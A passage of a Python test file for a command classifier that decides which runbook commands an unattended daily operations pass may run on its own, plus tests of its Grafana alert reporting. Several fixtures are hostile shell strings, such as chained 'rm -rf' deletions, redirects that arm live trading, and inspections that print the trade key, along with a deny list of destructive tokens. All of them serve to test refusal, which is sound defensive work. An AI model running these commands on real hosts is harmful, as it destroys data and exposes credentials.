def test_ops_node_md_s_own_censuses_are_autonomous_on_ops(cmd):
    # config-selector-ok: exact membership in the page's parsed inline-code spans, not a substring of its text
    assert cmd in set(re.findall(r"`([^`\n]+)`", (_RUNBOOKS / "ops-node.md").read_text()))
    assert ops_daily.classify_action(f"`{cmd}`", host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS


@pytest.mark.parametrize("cmd", ["sudo du -d 2 --delete /tmp", "sudo du -d x /tmp", "sudo du --inodes=1 /tmp"])
def test_the_du_shape_still_prepares_an_unknown_flag_a_non_integer_depth_or_a_valued_inodes(cmd):
    assert ops_daily.classify_action(f"`{cmd}`", host="ops", resolve=_identity) is ops_daily.Tier.PREPARED


@pytest.mark.parametrize(
    "cmd",
    [
        "sudo /tmp/du -xh -d 2 /",
        "sudo /home/zhaow/du -xh -d 2 /",
        "./du -sh /tmp",
        "/du -sh /tmp",
        "sudo infra/scripts/../../tmp/du -sh /tmp",
        "/tmp/sudo du -sh /tmp",
        "uv run python /tmp/grafana-query.py 'up'",
        "python3 /tmp/grafana-query.py 'up'",
        "bash /tmp/ops-postverify.sh",
        "ssh nas /tmp/docker ps",
        "sudo infra/scripts/du -xh -d 2 /",
        "ssh nas infra/scripts/docker ps",
        "docker exec zcrypto-engine infra/scripts/du -sh /tmp",
    ],
)
def test_a_head_under_another_directory_is_not_the_program_it_names(cmd):
    assert ops_daily.classify_action(f"`{cmd}`", host="ops", resolve=_identity) is ops_daily.Tier.PREPARED


@pytest.mark.parametrize(
    "cmd",
    [
        "grafana-query.py 'up'",
        "python3 grafana-query.py 'up'",
        "bash ops-postverify.sh",
        "sh ops-postverify.sh",
        "uv run grafana-query.py 'up'",
        "ssh zcrypto sudo python3 continuity.py",
        "/usr/local/bin/grafana-query.py 'up'",
        "/usr/bin/ops-postverify.sh",
        "ssh nas python3 infra/scripts/grafana-query.py 'up'",
        "ssh nas 'uv run python infra/scripts/grafana-query.py up'",
        "docker exec zcrypto-engine python3 infra/scripts/continuity.py",
    ],
)
def test_a_repo_script_runs_only_from_its_repo_path_on_ops(cmd):
    assert ops_daily.classify_action(f"`{cmd}`", host="ops", resolve=_identity) is ops_daily.Tier.PREPARED


def test_a_file_in_infra_scripts_named_like_a_system_command_changes_no_verdict(monkeypatch, tmp_path):
    (tmp_path / "du").write_text("")
    monkeypatch.setattr(ops_daily, "_REPO_SCRIPTS", tmp_path)
    assert ops_daily.classify_action("`du -sh /tmp`", host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS
    assert ops_daily.classify_action("`infra/scripts/du -sh /tmp`", host="ops", resolve=_identity) is ops_daily.Tier.PREPARED


@pytest.mark.parametrize(
    "cmd",
    [
        "/usr/bin/du -sh /tmp",
        "sudo /usr/local/bin/docker logs zcrypto-archive-pull --since 4h",
        "ssh nas /usr/local/bin/docker ps",
        "ssh nas 'sudo /usr/local/bin/docker ps'",
        "uv run python infra/scripts/grafana-query.py 'up'",
        "uv run python infra/scripts/continuity.py",
        "bash infra/scripts/ops-postverify.sh",
    ],
)
def test_a_head_under_a_system_or_repo_script_directory_is_its_bare_name(cmd):
    assert ops_daily.classify_action(f"`{cmd}`", host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS


def test_an_unrecognised_action_is_prepared_never_autonomous():
    assert ops_daily.classify_action("Frobnicate the widget.", host="ops", resolve=_identity) is ops_daily.Tier.PREPARED


_RUNBOOKS = Path(__file__).resolve().parents[1] / "infra/runbooks"
_DESTRUCTIVE = (
    "--replace",
    "--vacuum",
    "--apply",
    "--prune",
    "--force",
    " rm ",
    "systemctl stop",
    "systemctl restart",
    "docker restart",
    "docker stop",
    "docker rm",
    "converge.sh",
    # Closes every position and sells every non-EUR balance at market; never a read-only diagnostic.
    "zcrypto-flatten",
    # Destructive OR banned: a command CLAUDE.md forbids (an unscoped inspect, `docker exec … env`,
    # `docker compose config` -- each prints the container environment, and on the engine host that
    # is the live trade key) is not a read-only diagnostic either; counting it as one would make the
    # floor below measure something other than what it claims.
    "compose down",
    "compose up",
    "compose restart",
    "compose config",
    "docker run",
    "system prune",
    "image prune",
    "exec … env",
    # `{{json .Config}}` exactly -- NOT a prefix: `{{json .Config.Entrypoint}}` is on CLAUDE.md's
    # allowed list, and a prefix token would call a correct classification an offender.
    "{{json .Config}}",
    ".Config.Env",
    # The rolling canonical's two writers, a close being an `extend`: what either puts on the hub is never rewritten.
    "data rolling extend",
    "data rolling base",
)


def _destructive(command: str) -> bool:
    return any(tok in re.sub(r"\bcompose(?: (?:-f|--file) \S+)+", "compose", command) for tok in _DESTRUCTIVE)


@pytest.mark.parametrize("verb", ["up -d cache-proxy", "down", "restart", "config"])
def test_a_compose_command_naming_its_file_carries_the_bare_commands_token(verb):
    assert _destructive(f"sudo docker compose -f /opt/zcrypto-engine/compose.yaml {verb}")
    assert not _destructive("sudo docker compose -f /opt/zcrypto-engine/compose.yaml ps")


def _runbook_commands() -> list[str]:
    """Every backtick span AND every fenced-block line that parses as a command -- engine.md's
    `cycle --at … --replace` lives in a fenced block, invisible to a backtick-only sweep."""
    out, starters = (
        [],
        (
            "sudo ",
            "ssh ",
            "uv run ",
            "bash ",
            "docker ",
            "systemctl ",
            "journalctl ",
            "df ",
            "du ",
            "find ",
            "cat ",
            "grep ",
            "ls ",
            "curl ",
            "stat ",
        ),
    )
    for path in sorted(_RUNBOOKS.glob("*.md")):
        text = path.read_text()
        out += [s.strip() for s in re.findall(r"`([^`\n]+)`", text)]
        fenced, lines = False, text.splitlines()
        for line in lines:
            if line.strip().startswith("```"):
                fenced = not fenced
                continue
            if fenced or line.startswith("    "):
                out.append(line.strip())
    return [c for c in {c for c in out if c} if c.startswith(starters)]


def test_no_runbook_command_carrying_a_destructive_token_is_ever_autonomous():
    """The guard against the verb nobody imagined: it does not matter WHICH allowlist entry lets a
    runbook command through, only that no command carrying a destructive token does."""
    offenders = [
        c
        for c in _runbook_commands()
        if _destructive(c) and ops_daily.classify_action(f"`{c}`", host="zcrypto", resolve=_identity) is ops_daily.Tier.AUTONOMOUS
    ]
    assert not offenders, f"destructive commands classified autonomous: {offenders}"


def test_most_read_only_diagnostics_are_autonomous_on_ops():
    """The opposite failure: an allowlist so narrow the pass refuses its own diagnostics has moved
    halt-at-step-1 rather than fixed it. Close a red here by WIDENING the allowlist with
    corpus-justified read heads, never by narrowing the extraction -- that games a safety floor by
    shrinking its denominator."""
    reads = [c for c in _runbook_commands() if not _destructive(c)]
    autonomous = [
        c for c in reads if ops_daily.classify_action(f"`{c}`", host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS
    ]
    assert len(autonomous) / len(reads) >= 0.70, (
        f"only {len(autonomous)}/{len(reads)} read-only diagnostics classify autonomous; "
        f"refused sample: {sorted(c for c in reads if c not in autonomous)[:12]}"
    )


def test_the_stored_account_block_hashes_to_the_digest_its_section_prints():
    page = (_RUNBOOKS / "engine-procedures.md").read_text()
    section = page[page.index('<a name="engine-clear-stored-account"></a>') :]
    block = re.search(r"^```bash\n(.*?)^```$", section, re.S | re.M).group(1)
    # What the block's two `IFS= read -r -d ''` lines hold, and its check line hashes: each heredoc's body, whole.
    texts = [re.search(rf"<<'{tag}'\n(.*?\n){tag}\n", block, re.S).group(1) for tag in ("PY", "SH")]
    printed = re.search(r"sha256sum` prints `([0-9a-f]{64})`", section).group(1)

    assert hashlib.sha256("".join(texts).encode()).hexdigest() == printed, (
        "the block under engine-clear-stored-account no longer hashes to the digest its check line prints -- an "
        "operator's paste check would refuse the page's own block; an edit to the block states its new digest"
    )


def test_the_stored_account_check_line_hashes_both_texts_the_block_reads():
    page = (_RUNBOOKS / "engine-procedures.md").read_text()
    section = page[page.index('<a name="engine-clear-stored-account"></a>') :]
    command = re.search(r"`([^`]*sha256sum)` prints `[0-9a-f]{64}`", section).group(1)

    assert command == """printf '%s' "$ACCT_PY$ACCT_SH" | sha256sum""", (
        f"the check line under engine-clear-stored-account reads {command!r}: the digest beside it is of the Python "
        "text followed by the function's text, each whole, so another command prints another digest over a correct paste"
    )


def test_the_red_button_is_never_autonomous():
    """The unattended daily pass reads these runbooks and classifies every command in them. This
    one closes the whole book at market; nothing may ever run it without a person."""
    for command in ("sudo zcrypto-flatten", "sudo zcrypto-flatten --execute"):
        assert ops_daily.classify_action(f"`{command}`", host="zcrypto", resolve=_identity) is not ops_daily.Tier.AUTONOMOUS


# Every wrapping of the red button an operator or a runbook would really produce, each paired with a
# read command wearing the SAME wrapper: without the read half, a classifier that refuses everything
# -- or a typo in the button's spelling -- passes every row.
_RED_BUTTON_WRAPPINGS = (
    ("sudo zcrypto-flatten", "sudo docker logs zcrypto-engine --since 1h"),
    ("sudo zcrypto-flatten --execute", "sudo docker logs zcrypto-engine --since 1h"),
    ("sudo /usr/local/sbin/zcrypto-flatten --execute", "sudo docker logs zcrypto-engine --since 1h"),
    (
        "sudo docker exec zcrypto-engine zcrypto engine flatten --state-dir /var/lib/zcrypto-engine --execute",
        "sudo docker exec zcrypto-engine zcrypto engine exec-status",
    ),
    ("ssh zcrypto sudo zcrypto-flatten --execute", "ssh zcrypto sudo docker logs zcrypto-engine --since 1h"),
    ("zcrypto engine flatten --state-dir /var/lib/zcrypto-engine", "zcrypto engine exec-status"),
)


@pytest.mark.parametrize(("button", "read"), _RED_BUTTON_WRAPPINGS)
def test_no_wrapping_of_the_red_button_reaches_autonomous(button, read):
    """The button is refused through every wrapper `_RED_BUTTON_WRAPPINGS` spells it with, and the
    read wearing the same wrapper stays AUTONOMOUS."""
    assert ops_daily.classify_action(f"`{button}`", host="zcrypto", resolve=_identity) is ops_daily.Tier.PREPARED
    assert ops_daily.classify_action(f"`{read}`", host="zcrypto", resolve=_identity) is ops_daily.Tier.AUTONOMOUS


def test_the_classify_subcommand_is_what_the_skill_calls(capsys):
    """The skill branches on this exit code -- an incantation nobody runs is how a procedure's first
    instruction silently rots."""
    assert ops_daily.main(["classify", "--host", "ops", _ALLOY_RESTART]) == 0
    assert capsys.readouterr().out.strip() == "autonomous"
    assert ops_daily.main(["classify", "--host", "zcrypto", _ALLOY_RESTART]) == 3
    assert capsys.readouterr().out.strip() == "prepared"


def test_classify_without_a_host_prepares():
    """Not knowing where an action lands is not permission to run it."""
    assert ops_daily.main(["classify", _ALLOY_RESTART]) == 3


def test_the_cli_names_both_subcommands_when_misused(capsys):
    assert ops_daily.main(["frobnicate"]) == 2
    assert "classify" in capsys.readouterr().out


@pytest.mark.parametrize(
    "cmd",
    [
        "cat /etc/foo ; rm -rf /var/lib/zcrypto-engine/store",
        "docker logs zcrypto-capture; sudo systemctl restart zcrypto-capture",
        "docker logs zcrypto-capture & rm -rf /var/lib/zcrypto-capture",
        "echo $(sudo systemctl restart zcrypto-engine)",
        "echo 1 > /var/lib/zcrypto-engine/exec/armed",
        "echo 1 > /var/lib/zcrypto-engine/exec/kill",
        "curl -X DELETE https://healthchecks.io/api/v3/checks/abc",
        "curl -X POST https://example.invalid/api/annotations -d '{}'",
        "curl https://hc-ping.com/some-uuid",
        "docker inspect --format '{{json .Config}}' zcrypto-engine",
        "docker inspect --format '{{.Config.Env}}' zcrypto-engine",
        "docker inspect zcrypto-engine",
    ],
)
def test_shell_composition_and_write_shaped_reads_are_never_autonomous(cmd):
    """Shell composition and write-shaped reads are PREPARED: a redirect into `exec/armed` arms the
    live venue executor, a GET to a ping URL marks a dead-man alive, and `{{json .Config}}` prints
    the engine's Kraken trade key -- no runbook contains such a command, so they are pinned here by
    construction rather than by the corpus."""
    assert ops_daily.classify_action(cmd, host="zcrypto", resolve=_identity) is ops_daily.Tier.PREPARED


_PING_TAIL = "aB3_-aB3_-aB3_-aB3_-x9/zcrypto-capture"


@pytest.mark.parametrize(
    "url",
    [
        f"https://zcrypto-hc.zhaow.me/ping/{_PING_TAIL}",
        f"https://zcrypto-hc.zhaow.me:443/ping/{_PING_TAIL}",
        f"https://zcrypto-hc.zhaow.me:0443/ping/{_PING_TAIL}",
        f"https://user@zcrypto-hc.zhaow.me/ping/{_PING_TAIL}",
        "https://hc-ping.com:443/aB3_-aB3_-aB3_-aB3_-x9",
        # curl removes dot segments before it sends, reading `%2e` as a dot and `a%2f..` as one segment.
        f"https://zcrypto-hc.zhaow.me/./ping/{_PING_TAIL}",
        f"https://zcrypto-hc.zhaow.me/x/../ping/{_PING_TAIL}",
        f"https://zcrypto-hc.zhaow.me/x/%2e%2e/ping/a%2f../../{_PING_TAIL}",
        # A trailing-dot FQDN names the same host, and curl decodes a percent-encoded one.
        f"https://zcrypto-hc.zhaow.me./ping/{_PING_TAIL}",
        f"https://zcrypto-hc.zhaow.me.:443/ping/{_PING_TAIL}",
        f"https://zcrypto-hc.zhaow.m%45/ping/{_PING_TAIL}",
        # The app decodes the path curl sent before it routes.
        f"https://zcrypto-hc.zhaow.me/%70ing/{_PING_TAIL}",
        f"https://zcrypto-hc.zhaow.me/%70ing/a%2f../../{_PING_TAIL}",
        # A proxy merges a doubled slash, and one may decode `%2f` before it removes dot segments.
        f"https://zcrypto-hc.zhaow.me//ping/{_PING_TAIL}",
        f"https://zcrypto-hc.zhaow.me/x%2f..%2fping/{_PING_TAIL}",
        # An empty authority: each row carries a step past the floor, which matches `zcrypto-hc.zhaow.me/ping` as a substring.
        f"https:///zcrypto-hc.zhaow.me/./ping/{_PING_TAIL}",
        f"https:///zcrypto-hc.zhaow.me/%70ing/{_PING_TAIL}",
    ],
)
def test_a_ping_url_is_prepared_however_it_is_spelled(url):
    assert ops_daily.classify_action(f"curl -fsS {url}", host="zcrypto", resolve=_identity) is ops_daily.Tier.PREPARED


@pytest.mark.parametrize(
    "cmd",
    [
        # Operator SPELLINGS: `shlex(punctuation_chars=True)` emits each run of `();<>|&` as ONE
        # token -- `|&` runs the second command, and all three `&>` forms redirect.
        "echo pwned |& rm -rf /tmp/probe_target",
        "echo x |& rm -rf /var/lib/zcrypto-capture",
        "echo x |& sudo systemctl restart zcrypto-engine",
        "echo pwned >& /tmp/probe_redir_both",
        "echo pwned &> /tmp/probe_amp_redir",
        "echo pwned &>> /tmp/probe_amp_append",
        "cat /etc/hostname ;; rm -rf /tmp/x",
        # Writes through an OPERAND, not a verb -- `sort -o FILE`, and uniq's second positional is
        # its output file -- so no list of flags can catch a filename that is one by position.
        "sort -o /tmp/probe_sort_out /etc/hostname",
        "uniq /etc/hostname /tmp/probe_uniq_out",
        "cat /etc/hostname | tee /tmp/probe_tee",
        # journalctl's maintenance writes, beside the `--vacuum-size` that was an earlier Critical.
        "journalctl --update-catalog",
        "journalctl --sync",
        "journalctl --relinquish-var",
        # `date -s` sets the system clock, and the runbooks sudo.
        "date -s '2020-01-01 00:00:00'",
        "date --set=2020-01-01",
    ],
)
def test_the_round_three_escapes_are_refused(cmd):
    """Each string mutates in real bash and is refused on every host -- kept as fixtures because a
    guard is unproven until the defect it names is seen to trip it."""
    for host in ("zcrypto", "ops", "nas"):
        assert ops_daily.classify_action(cmd, host=host, resolve=_identity) is ops_daily.Tier.PREPARED, host


@pytest.mark.parametrize(
    "cmd,host",
    [
        ("sudo /usr/local/bin/docker logs --since 3h zcrypto-archive-pull | tail -50", "nas"),
        ("sudo docker inspect grafana-alloy --format '{{.State.Status}} {{.RestartCount}} {{.State.OOMKilled}}'", "ops"),
        ("sudo docker exec zcrypto-engine zcrypto engine exec-status", "zcrypto"),
        ("uv run python infra/scripts/grafana-query.py 'up{job=\"capture_app\"}'", "ops"),
        ("uv run python infra/scripts/grafana-query.py 'count(up{host=\"zcrypto-mon\"})'", "ops"),
        (
            'uv run python infra/scripts/grafana-query.py --loki \'sum(count_over_time({host="ops", container!="liquidations"}[2h]))\'',
            "ops",
        ),
        (
            "uv run python infra/scripts/grafana-query.py --loki "
            '\'sum by (level) (count_over_time({host="zcrypto-hc", container="hc"} |= "is now running" [1h]))\'',
            "ops",
        ),
        ("sudo docker logs --since 5h zcrypto-engine | grep 'not scored'", "zcrypto"),
    ],
)
def test_the_wrappers_and_quoting_the_runbooks_really_use(cmd, host):
    """The runbooks' own spellings stay AUTONOMOUS: a stage is tokenised quote-aware, since an argument's quotes hold
    spaces, braces and `|`."""
    assert ops_daily.classify_action(cmd, host=host, resolve=_identity) is ops_daily.Tier.AUTONOMOUS


def test_the_query_tool_takes_no_stack_flag():
    step = "uv run python infra/scripts/grafana-query.py --stack mon 'up'"
    assert ops_daily.classify_action(step, host="ops", resolve=_identity) is ops_daily.Tier.PREPARED


def test_a_peeled_docker_exec_payload_is_re_examined_never_trusted():
    """`docker exec` is peeled so its payload can be judged -- the peel must not BE the judgement.

    Same container, same wrapper, opposite verdicts: only the payload separates them."""
    assert (
        ops_daily.classify_action("sudo docker exec zcrypto-engine zcrypto engine exec-status", host="zcrypto", resolve=_identity)
        is ops_daily.Tier.AUTONOMOUS
    )
    assert (
        ops_daily.classify_action("sudo docker exec zcrypto-archive-pull rm -f /tmp/gate-cache.json", host="nas", resolve=_identity)
        is ops_daily.Tier.PREPARED
    )


@pytest.mark.parametrize(
    "cmd",
    [
        "sudo docker logs grafana-alloy --since 1h 2>&1 | grep -iE 'collector|error'",
        "sudo docker logs zcrypto-capture 2>&1 | grep -E 'checksum desync|desync recovery'",
        "sudo docker inspect --format '{{.State.Status}} {{.RestartCount}}' zcrypto-engine",
        "curl -fsS http://127.0.0.1:12345/metrics",
        "curl -fsS -m 20 https://zcrypto-hc.zhaow.me/api/v3/status/",
    ],
)
def test_the_true_positives_still_pass(cmd):
    """The other half of the bargain: a guard that refuses everything is not a guard, it is an
    outage. A quoted pipe is data, not composition."""
    assert ops_daily.classify_action(cmd, host="zcrypto", resolve=_identity) is ops_daily.Tier.AUTONOMOUS


def test_an_alert_that_fired_and_resolved_overnight_reaches_the_report():
    """An alert that fired and cleared overnight is invisible to `firing_now`, so it must reach the
    report, the exit code and the journal through `fired_in_window` -- or a day whose only event
    self-resolved reads all-clear."""
    rules = _rules(
        {
            "name": "Capture · stream silent",
            "uid": "zcrypto-capture-stream-silent",
            "state": "inactive",
            "labels": {"severity": "critical"},
            "annotations": {"summary": "Runbook: infra/runbooks/capture.md#zcrypto-capture-stream-silent"},
            "alerts": [],
        }
    )
    history = {
        "schema": {"fields": [{"name": "time"}, {"name": "line"}, {"name": "labels"}]},
        "data": {
            "values": [
                [1787987260000, 1787990860000],
                [
                    {
                        "previous": "Pending",
                        "current": "Alerting",
                        "ruleUID": "zcrypto-capture-stream-silent",
                        "ruleTitle": "Capture · stream silent",
                    },
                    {
                        "previous": "Alerting",
                        "current": "Normal",
                        "ruleUID": "zcrypto-capture-stream-silent",
                        "ruleTitle": "Capture · stream silent",
                    },
                ],
                [{}, {}],
            ]
        },
    }
    read = ops_daily.read_alerts("tok", now=NOW, window=DAY, opener=_canned(rules, history))
    assert read.firing_now == [], "it is not firing now -- that is the point"
    assert [a.uid for a in read.fired_in_window] == ["zcrypto-capture-stream-silent"]
    assert read.fired_in_window[0].runbook == "infra/runbooks/capture.md#zcrypto-capture-stream-silent"
    # Reading it is half the job; the pass's artefacts are the report and the journal paragraph, and
    # a `read_alerts` assertion alone cannot tell a rendered list from a discarded one.
    report = _report(alerts=read)
    assert "zcrypto-capture-stream-silent" in report.markdown()
    assert "infra/runbooks/capture.md#zcrypto-capture-stream-silent" in report.markdown()
    assert report.exit_code == 1 and report.verdict_word == "attention"
    assert "zcrypto-capture-stream-silent" in report.journal_paragraph()


def test_a_normal_instance_does_not_contribute_its_host_to_a_firing_rule():
    """The rules API lists instances in EVERY state, so a rule grouped `by (host, system)` that is
    Alerting on the primary and Normal on the secondary names only the primary -- naming both sends
    the operator to create a silence on a host that never fired."""
    payload = _rules(
        {
            "name": "Capture · venue not online",
            "uid": "zcrypto-capture-venue-not-online",
            "state": "firing",
            "labels": {"severity": "warning"},
            "annotations": {"summary": "Runbook: infra/runbooks/capture.md#zcrypto-capture-venue-not-online"},
            "alerts": [
                {"state": "Normal", "activeAt": None, "labels": {"host": "zcrypto-red"}},
                {"state": "Alerting", "activeAt": "2026-08-29T10:00:00Z", "labels": {"host": "zcrypto"}},
            ],
        }
    )
    read = ops_daily.read_alerts("tok", now=NOW, window=DAY, opener=_canned(payload, _EMPTY_HISTORY))
    assert read.firing_now[0].hosts == ("zcrypto",)
    # `active_at` comes from the same filtered set, or a Normal instance's absent one wins by position.
    assert read.firing_now[0].active_at == "2026-08-29T10:00:00Z"


@pytest.mark.parametrize("state", [None, "", "Normal"])
def test_an_instance_the_api_does_not_call_alerting_contributes_no_host(state):
    """Default-DENY on the instance's own state: an instance the code cannot prove is firing names no
    host, and the `[{}]` sentinel is restored after the filter rather than smuggled through it as a
    default."""
    payload = _rules(
        {
            "name": "Capture · venue not online",
            "uid": "zcrypto-capture-venue-not-online",
            "state": "firing",
            "labels": {"severity": "warning"},
            "annotations": {"summary": "Runbook: infra/runbooks/capture.md#zcrypto-capture-venue-not-online"},
            "alerts": [
                {"state": "Alerting", "activeAt": "2026-08-29T10:00:00Z", "labels": {"host": "zcrypto"}},
                {"state": state, "activeAt": "2026-08-29T09:00:00Z", "labels": {"host": "zcrypto-red"}},
            ],
        }
    )
    read = ops_daily.read_alerts("tok", now=NOW, window=DAY, opener=_canned(payload, _EMPTY_HISTORY))
    assert read.firing_now[0].hosts == ("zcrypto",)


def test_a_firing_rule_that_arrives_with_no_instances_still_names_its_mapped_host():
    """The synthetic instance standing in for an empty `alerts` array must survive the state filter
    that has no state to read, or `_UID_HOST` -- consulted per instance -- is never consulted."""
    payload = _rules(
        {
            "name": "Alloy dark",
            "uid": "zcrypto-alloy-dark-nas",
            "state": "firing",
            "labels": {"severity": "critical"},
            "annotations": {"summary": "Runbook: infra/runbooks/observability.md#zcrypto-alloy-dark-nas"},
            "alerts": [],
        }
    )
    read = ops_daily.read_alerts("tok", now=NOW, window=DAY, opener=_canned(payload, _EMPTY_HISTORY))
    assert read.firing_now[0].hosts == ("nas",)


def _history(*transitions):
    """The live frame shape: three columns named by `schema.fields`, identity in `line`."""
    return {
        "schema": {"fields": [{"name": "time"}, {"name": "line"}, {"name": "labels"}]},
        "data": {
            "values": [
                [1787987260000 + i * 1000 for i in range(len(transitions))],
                list(transitions),
                [{} for _ in transitions],
            ]
        },
    }


@pytest.mark.parametrize(
    ("current", "reaches"),
    [
        ("Alerting", True),
        # Drill K measured `Pending (NoData) -> Alerting (NoData)` off this endpoint, and these rules
        # carry `noDataState: Alerting` deliberately, so an exact match on "Alerting" drops them.
        ("Alerting (NoData)", True),
        ("Alerting (Error)", False),
        # An Alerting reason nobody has measured yet costs one report line if admitted and a silent
        # all-clear over a page if dropped, so the filter is a prefix minus Error rather than a list.
        ("Alerting (KeepLast)", True),
        # ... and a compound reason naming Error is still Grafana failing to read its own datasource.
        ("Alerting (Error, KeepLast)", False),
    ],
)
def test_the_history_admits_a_real_firing_and_its_nodata_sentinel_but_not_a_datasource_error(current, reaches):
    rules = _rules(
        {
            "name": "Engine · cycle stale",
            "uid": "zcrypto-engine-cycle-stale",
            "state": "inactive",
            "labels": {"severity": "critical"},
            "annotations": {"summary": "Runbook: infra/runbooks/engine.md#zcrypto-engine-cycle-stale"},
            "alerts": [],
        }
    )
    history = _history({"previous": "Pending", "current": current, "ruleUID": "zcrypto-engine-cycle-stale", "ruleTitle": "t"})
    read = ops_daily.read_alerts("tok", now=NOW, window=DAY, opener=_canned(rules, history))
    assert bool(read.fired_in_window) is reaches


def test_a_history_alert_takes_the_host_from_its_own_labels():
    rules = _rules(
        {
            "name": "Gate · exporter stale",
            "uid": "zcrypto-gate-exporter-stale",
            "state": "inactive",
            "labels": {"severity": "critical"},
            "annotations": {"summary": "Runbook: infra/runbooks/gate.md#zcrypto-gate-exporter-stale"},
            "alerts": [],
        }
    )
    history = _history(
        {
            "previous": "Pending",
            "current": "Alerting",
            "ruleUID": "zcrypto-gate-exporter-stale",
            "ruleTitle": "t",
            "labels": {"host": "nas"},
        }
    )
    read = ops_daily.read_alerts("tok", now=NOW, window=DAY, opener=_canned(rules, history))
    assert read.fired_in_window[0].hosts == ("nas",)


def test_a_history_alert_gathers_every_host_that_fired_not_just_the_first_row():
    """One rule fires once per host, so the history carries a row each: keeping the first row alone
    under-reports a fleet-wide event exactly as reading `instances[0]` did."""
    rules = _rules(
        {
            "name": "Capture · every book stream on a host is silent",
            "uid": "zcrypto-capture-all-streams-silent",
            "state": "inactive",
            "labels": {"severity": "critical"},
            "annotations": {"summary": "Runbook: infra/runbooks/capture.md#zcrypto-capture-all-streams-silent"},
            "alerts": [],
        }
    )
    uid = "zcrypto-capture-all-streams-silent"
    history = _history(
        {"previous": "Normal", "current": "Alerting", "ruleUID": uid, "ruleTitle": "t", "labels": {"host": "zcrypto"}},
        {"previous": "Normal", "current": "Alerting", "ruleUID": uid, "ruleTitle": "t", "labels": {"host": "zcrypto-red"}},
    )
    read = ops_daily.read_alerts("tok", now=NOW, window=DAY, opener=_canned(rules, history))
    assert [a.uid for a in read.fired_in_window] == [uid], "still ONE Alert per rule"
    assert read.fired_in_window[0].hosts == ("zcrypto", "zcrypto-red")


def test_an_alert_still_firing_is_not_also_listed_as_cleared():
    """`fired_in_window` is SEEDED from `firing_now`, so the two overlap by construction; rendering
    it raw prints every standing alert twice and inflates the journal line."""
    still_firing = ops_daily.Alert(
        "zcrypto-capture-venue-not-online", "t", "firing", None, "infra/runbooks/capture.md#x", ("zcrypto",)
    )
    report = _report(alerts=ops_daily.AlertsRead(firing_now=[still_firing], fired_in_window=[still_firing]))
    assert report.markdown().count("zcrypto-capture-venue-not-online") == 1
    assert "fired and cleared" not in report.markdown()


_H13 = datetime(2026, 8, 28, 13, tzinfo=timezone.utc)
_H07 = datetime(2026, 8, 29, 7, tzinfo=timezone.utc)


def _stamped(*rows):
    """`_history`, each transition at the instant paired with it."""
    return {
        "schema": {"fields": [{"name": "time"}, {"name": "line"}, {"name": "labels"}]},
        "data": {"values": [[int(at.timestamp() * 1000) for at, _ in rows], [line for _, line in rows], [{} for _ in rows]]},
    }


def _transition(uid, current, previous="Normal"):
    return {"previous": previous, "current": current, "ruleUID": uid, "ruleTitle": "t"}


def _failing_after(*payloads):
    """An opener answering with the payloads given, then failing the next request as a dropped link does."""
    queue = list(payloads)

    @contextlib.contextmanager
    def opener(request, timeout=None):
        if not queue:
            raise urllib.error.URLError("down")
        yield io.BytesIO(json.dumps(queue.pop(0)).encode())

    return opener


def test_the_history_counts_evaluation_error_transitions_by_hour_and_rule_across_chunks():
    first_chunk = _stamped(
        (_H13 + timedelta(minutes=5), _transition("zcrypto-a", "Alerting (Error)")),
        (_H13 + timedelta(minutes=20), _transition("zcrypto-a", "Normal", previous="Alerting (Error)")),
        (_H13 + timedelta(minutes=40), _transition("zcrypto-b", "Normal (Error)")),
        (_H13 + timedelta(minutes=50), _transition("zcrypto-a", "Alerting (Error)")),
        (_H13 + timedelta(minutes=55), _transition("zcrypto-c", "Alerting")),
    )
    last_chunk = _stamped((_H07 + timedelta(minutes=10), _transition("zcrypto-a", "Alerting (Error, KeepLast)")))
    opener = _canned(_rules(), first_chunk, _EMPTY_HISTORY, _EMPTY_HISTORY, last_chunk)
    read = ops_daily.read_alerts("tok", now=NOW, window=DAY, opener=opener)
    assert read.unreadable is None
    assert dict(read.evaluation_errors) == {(_H13, "zcrypto-a"): 2, (_H13, "zcrypto-b"): 1, (_H07, "zcrypto-a"): 1}
    assert [a.uid for a in read.fired_in_window] == ["zcrypto-c"], "an (Error) row stays out of fired-in-window"
    md = _report(alerts=read).markdown().splitlines()
    line = "Grafana evaluation errors in the window, outside the verdict: 4 transitions across 2 rules, by hour 08-28 13Z (3), 08-29 07Z (1)"
    assert line in md
    assert md.index("## Alerts firing") < md.index(line) < md.index("## Fleet checks")


def test_an_evaluation_error_is_counted_by_the_one_chunk_whose_requested_bounds_hold_it():
    # `now` off the whole second, as a live run's is: each chunk asks for whole seconds, the first chunk's `to` being the
    # second's `from`, and `after_it` lies before the second chunk's own start but inside what that chunk asked for.
    now = NOW + timedelta(microseconds=456789)
    boundary = datetime(2026, 8, 28, 18, tzinfo=timezone.utc)
    on_the_shared_second = (boundary, _transition("zcrypto-a", "Alerting (Error)"))
    after_it = (boundary + timedelta(milliseconds=300), _transition("zcrypto-b", "Normal (Error)"))
    opener = _canned(_rules(), _stamped(on_the_shared_second), _stamped(on_the_shared_second, after_it), _EMPTY_HISTORY)
    read = ops_daily.read_alerts("tok", now=now, window=DAY, opener=opener)
    assert read.unreadable is None
    assert dict(read.evaluation_errors) == {(boundary, "zcrypto-a"): 1, (boundary, "zcrypto-b"): 1}
    assert read.fired_in_window == []


def test_a_window_without_an_evaluation_error_prints_no_line_for_them():
    history = _stamped(
        (_H13, _transition("zcrypto-c", "Alerting")),
        (_H13 + timedelta(minutes=9), _transition("zcrypto-c", "Normal", previous="Alerting")),
    )
    read = ops_daily.read_alerts("tok", now=NOW, window=DAY, opener=_canned(_rules(), history, _EMPTY_HISTORY))
    assert not read.evaluation_errors
    report = _report(alerts=read)
    assert "evaluation error" not in report.markdown().lower()
    assert "evaluation error" not in report.journal_paragraph().lower()


def test_evaluation_errors_move_neither_the_verdict_nor_the_exit_code():
    report = _report(alerts=ops_daily.AlertsRead(evaluation_errors=Counter({(_H13, "zcrypto-a"): 1})))
    assert (report.exit_code, report.verdict_word) == (0, "all-clear")
    assert "**Verdict: all-clear** (exit 0)" in report.markdown()
    assert (
        "Grafana evaluation errors in the window, outside the verdict: 1 transition across 1 rule, by hour 08-28 13Z (1)"
        in report.markdown().splitlines()
    )


def test_the_journal_paragraph_carries_the_evaluation_error_clause():
    errors = Counter({(_H07, "zcrypto-a"): 1, (_H13, "zcrypto-a"): 2, (_H13, "zcrypto-b"): 1})
